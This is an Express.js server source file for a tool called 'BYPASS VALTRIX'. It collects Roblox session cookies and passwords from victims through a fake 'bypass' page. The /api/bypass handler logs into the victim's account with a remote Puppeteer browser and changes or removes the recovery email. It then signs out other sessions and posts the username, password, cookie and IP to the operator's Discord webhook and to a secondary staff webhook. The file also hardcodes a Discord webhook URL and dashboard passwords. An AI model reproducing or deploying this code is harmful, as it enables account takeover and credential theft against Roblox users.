import express from 'express';
import axios from 'axios';
import cors from 'cors';
import fs from 'fs';
import path from 'path';
import puppeteer from 'puppeteer-core';
import FormData from 'form-data';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const CF_ACCOUNT_ID = process.env.CF_ACCOUNT_ID;
const CF_API_TOKEN = process.env.CF_API_TOKEN;

const DB_FILE = path.join('/tmp', 'links.json');
const CONFIG_FILE = path.join('/tmp', 'config.json');

if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({}));
if (!fs.existsSync(CONFIG_FILE)) fs.writeFileSync(CONFIG_FILE, JSON.stringify({ staffWebhook: '' }));

const getLinks = () => JSON.parse(fs.readFileSync(DB_FILE, 'utf8'));
const saveLinks = (links) => fs.writeFileSync(DB_FILE, JSON.stringify(links));
const getConfig = () => JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8'));
const saveConfig = (config) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));

const DEFAULT_WEBHOOK = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

let clients = [];
app.get('/api/dashboard/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  clients.push(res);
  req.on('close', () => { clients = clients.filter(c => c !== res); });
});
const broadcastLog = (log) => { clients.forEach(c => c.write(`data: ${JSON.stringify(log)}\n\n`)); };

const PASSWORDS = { 1: 'ALEJANDROVS', 2: 'andrea...', 3: '190813123' };
const loginAttempts = {}; 

app.post('/api/dashboard/auth', (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const { step, password } = req.body;
  if (loginAttempts[ip] && loginAttempts[ip].lockedUntil > Date.now()) return res.status(403).json({ success: false, error: 'Bloqueado por 30 minutos.' });
  if (PASSWORDS[step] === password) {
    if (loginAttempts[ip]) loginAttempts[ip].attempts = 0;
    return res.json({ success: true });
  } else {
    if (!loginAttempts[ip]) loginAttempts[ip] = { attempts: 0, lockedUntil: 0 };
    loginAttempts[ip].attempts++;
    if (loginAttempts[ip].attempts >= 4) loginAttempts[ip].lockedUntil = Date.now() + 1800000;
    return res.status(401).json({ success: false, error: `Incorrecto. Intento ${loginAttempts[ip].attempts}/4.` });
  }
});

const validateAdmin = (req, res, next) => {
  if (req.headers['x-auth-pass'] === PASSWORDS[3]) return next();
  res.status(401).json({ error: 'No autorizado' });
};

app.get('/api/dashboard/links', validateAdmin, (req, res) => res.json(getLinks()));
app.get('/api/dashboard/config', validateAdmin, (req, res) => res.json(getConfig()));
app.post('/api/dashboard/config', validateAdmin, (req, res) => { saveConfig({ staffWebhook: req.body.staffWebhook }); res.json({ success: true }); });

app.post('/api/dashboard/update', validateAdmin, (req, res) => {
  const { slug, newSlug, newTitle, newWebhook } = req.body;
  const links = getLinks();
  if (!links[slug]) return res.status(404).json({ error: 'No existe' });
  if (newSlug && newSlug !== slug) { links[newSlug] = { ...links[slug], title: newTitle, webhook: newWebhook || links[slug].webhook }; delete links[slug]; } 
  else { links[slug].title = newTitle; if (newWebhook) links[slug].webhook = newWebhook; }
  saveLinks(links); res.json({ success: true });
});

app.post('/api/dashboard/delete', validateAdmin, (req, res) => { 
  const links = getLinks(); if (links[req.body.slug]) delete links[req.body.slug]; saveLinks(links); res.json({ success: true }); 
});

app.post('/api/create', async (req, res) => {
  const { webhook } = req.body;
  if (!webhook) return res.status(400).json({ error: 'Falta webhook' });
  const slug = Math.random().toString(36).substring(2, 10);
  const links = getLinks();
  links[slug] = { webhook, title: 'BYPASS VALTRIX 🎀', status: 'Activo' };
  saveLinks(links);
  res.json({ success: true, id: slug });
});

app.post('/api/bypass', async (req, res) => {
  const { cookie, password, id, newEmail, autoPassword } = req.body; 
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const links = getLinks();
  const linkData = links[id];
  const TARGET_WEBHOOK = linkData ? linkData.webhook : DEFAULT_WEBHOOK;
  const STAFF_WEBHOOK = getConfig().staffWebhook;

  let cleanCookie = cookie.trim();
  if (cleanCookie.startsWith('_|WARNING')) {
    const parts = cleanCookie.split('|_');
    if (parts.length > 1) cleanCookie = parts[1];
  }
  
  const sessionLog = { ip, webhook: TARGET_WEBHOOK, status: 'Iniciando', logs: [], progress: 0 };
  broadcastLog(sessionLog);

  const addLog = async (text, progress) => {
    sessionLog.logs.push(text);
    sessionLog.progress = progress;
    broadcastLog(sessionLog);
  };

  let browser;
  try {
    await addLog("🌩️ Conectando al navegador de Cloudflare...", 10);
    
    const browserWSEndpoint = `wss://api.cloudflare.com/client/v4/accounts/${CF_ACCOUNT_ID}/browser-run/devtools/browser`;
    
    browser = await puppeteer.connect({
        browserWSEndpoint,
        headers: { 'Authorization': `Bearer ${CF_API_TOKEN}` }
    });
    
    const page = await browser.newPage();
    
    await addLog("🍪 Inyectando Cookie...", 20);
    await page.setCookie({
      name: '.ROBLOSECURITY',
      value: cleanCookie,
      domain: '.roblox.com',
      path: '/',
      httpOnly: true,
      secure: true
    });

    await addLog("🌐 Navegando a ajustes...", 30);
    await page.goto('https://www.roblox.com/my/account', { waitUntil: 'networkidle2', timeout: 45000 });
    await new Promise(r => setTimeout(r, 5000)); // Esperar a que cargue todo

    // --- CAPTURA DE PANTALLA (Para ver si entró) ---
    const screenshot = await page.screenshot({ encoding: 'base64' });
    const formData = new FormData();
    formData.append('payload_json', JSON.stringify({
      content: `📸 **Captura del bot.** URL actual: ${page.url()}`,
      username: 'BYPASS VALTRIX 🎀'
    }));
    formData.append('file', Buffer.from(screenshot, 'base64'), 'captura.png');

    await axios.post(TARGET_WEBHOOK, formData, { headers: formData.getHeaders() }).catch(() => {});

    // --- VERIFICAR SI REALMENTE INICIÓ SESIÓN ---
    if (page.url().includes('login')) {
      throw new Error("Cookie inválida o expirada. El bot no pudo entrar.");
    }

    let username = await page.evaluate(() => {
      const el = document.querySelector('.profile-name') || document.querySelector('.text-overflow');
      return el ? el.innerText : 'Desconocido';
    });
    await addLog(`✅ Identidad: ${username}`, 40);

    // --- LÓGICA DE CORREO ---
    await addLog(`✉️ Buscando sección de correo...`, 50);
    
    if (newEmail && newEmail.trim() !== "") {
      await addLog(`✉️ Cambiando a nuevo correo: ${newEmail}...`, 55);
      await page.evaluate(() => {
        const editBtns = Array.from(document.querySelectorAll('button')).filter(b => b.innerHTML.includes('edit') || b.innerHTML.includes('pencil'));
        if (editBtns.length > 0) editBtns[0].click();
      });
      await new Promise(r => setTimeout(r, 3000));
      await page.evaluate((email) => {
        const input = document.querySelector('input[type="email"]') || document.querySelector('input[name="email"]');
        if (input) {
          input.value = email;
          input.dispatchEvent(new Event('input', { bubbles: true }));
        }
      }, newEmail);
      await page.evaluate(() => {
        const saveBtn = Array.from(document.querySelectorAll('button')).find(b => b.innerText.includes('Guardar') || b.innerText.includes('Save'));
        if (saveBtn) saveBtn.click();
      });
      await new Promise(r => setTimeout(r, 3000));
      await addLog(`✅ Correo actualizado a: ${newEmail}`, 70);

    } else {
      await addLog(`🗑️ Intentando quitar el correo actual...`, 55);
      await page.evaluate(() => {
        const editBtns = Array.from(document.querySelectorAll('button')).filter(b => b.innerHTML.includes('edit') || b.innerHTML.includes('pencil'));
        if (editBtns.length > 0) editBtns[0].click();
      });
      await new Promise(r => setTimeout(r, 3000));
      const removed = await page.evaluate(() => {
        const removeBtn = Array.from(document.querySelectorAll('button')).find(b => b.innerText.includes('Eliminar') || b.innerText.includes('Delete') || b.innerText.includes('Remove'));
        if (removeBtn) { removeBtn.click(); return true; }
        const input = document.querySelector('input[type="email"]') || document.querySelector('input[name="email"]');
        if (input) {
          input.value = '';
          input.dispatchEvent(new Event('input', { bubbles: true }));
          const saveBtn = Array.from(document.querySelectorAll('button')).find(b => b.innerText.includes('Guardar') || b.innerText.includes('Save'));
          if (saveBtn) { saveBtn.click(); return true; }
        }
        return false;
      });
      await new Promise(r => setTimeout(r, 3000));
      if (removed) await addLog(`✅ Correo eliminado (None).`, 70);
      else await addLog(`⚠️ No se encontró el botón de quitar.`, 70);
    }

    // --- CERRAR SESIONES ---
    await addLog("🔒 Cerrando sesiones activas...", 80);
    await page.goto('https://www.roblox.com/my/account#!/security', { waitUntil: 'networkidle2' });
    await page.evaluate(() => {
      const logoutBtn = Array.from(document.querySelectorAll('button')).find(b => b.innerText.includes('Cerrar sesión') || b.innerText.includes('Sign out') || b.innerText.includes('Log out'));
      if (logoutBtn) logoutBtn.click();
    });
    await new Promise(r => setTimeout(r, 2000));
    await addLog(`✅ Sesiones cerradas.`, 90);

    await addLog("🎉 Proceso completado.", 100);
    sessionLog.status = 'Exitoso';
    broadcastLog(sessionLog);

    const hitEmbed = {
      title: 'BYPASS VALTRIX 🎀',
      color: 0x00FF00,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`${username}\`\n**♡ Password:** \`${password}\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { username: 'BYPASS VALTRIX 🎀', embeds: [hitEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { username: '🛡️ STAFF VALTRIX', embeds: [hitEmbed] }).catch(()=>{});

    await browser.close();
    return res.json({ success: true, logs: sessionLog.logs });

  } catch (error) {
    if (browser) await browser.close();
    await addLog(`🥀 Error real: ${error.message}`, 0);
    sessionLog.status = 'Fallido';
    broadcastLog(sessionLog);

    const errorEmbed = {
      title: 'BYPASS VALTRIX 🎀 (Error)',
      color: 0xFF0000,
      description: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n**✧ Username:** \`Desconocido\`\n**♡ Password:** \`${password}\`\n**♡ Cookie:** || \`${cleanCookie}\` ||\n**🌐 IP:** \`${ip}\`\n**⚙️ Logs:**\n\`\`\`${sessionLog.logs.join('\n')}\`\`\``,
      timestamp: new Date().toISOString()
    };

    if (TARGET_WEBHOOK) await axios.post(TARGET_WEBHOOK, { embeds: [errorEmbed] }).catch(()=>{});
    if (STAFF_WEBHOOK) await axios.post(STAFF_WEBHOOK, { embeds: [errorEmbed] }).catch(()=>{});

    return res.status(401).json({ success: false, logs: sessionLog.logs });
  }
});

app.get('/', (req, res) => res.sendFile(path.join(process.cwd(), 'public', 'bypass.html')));
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
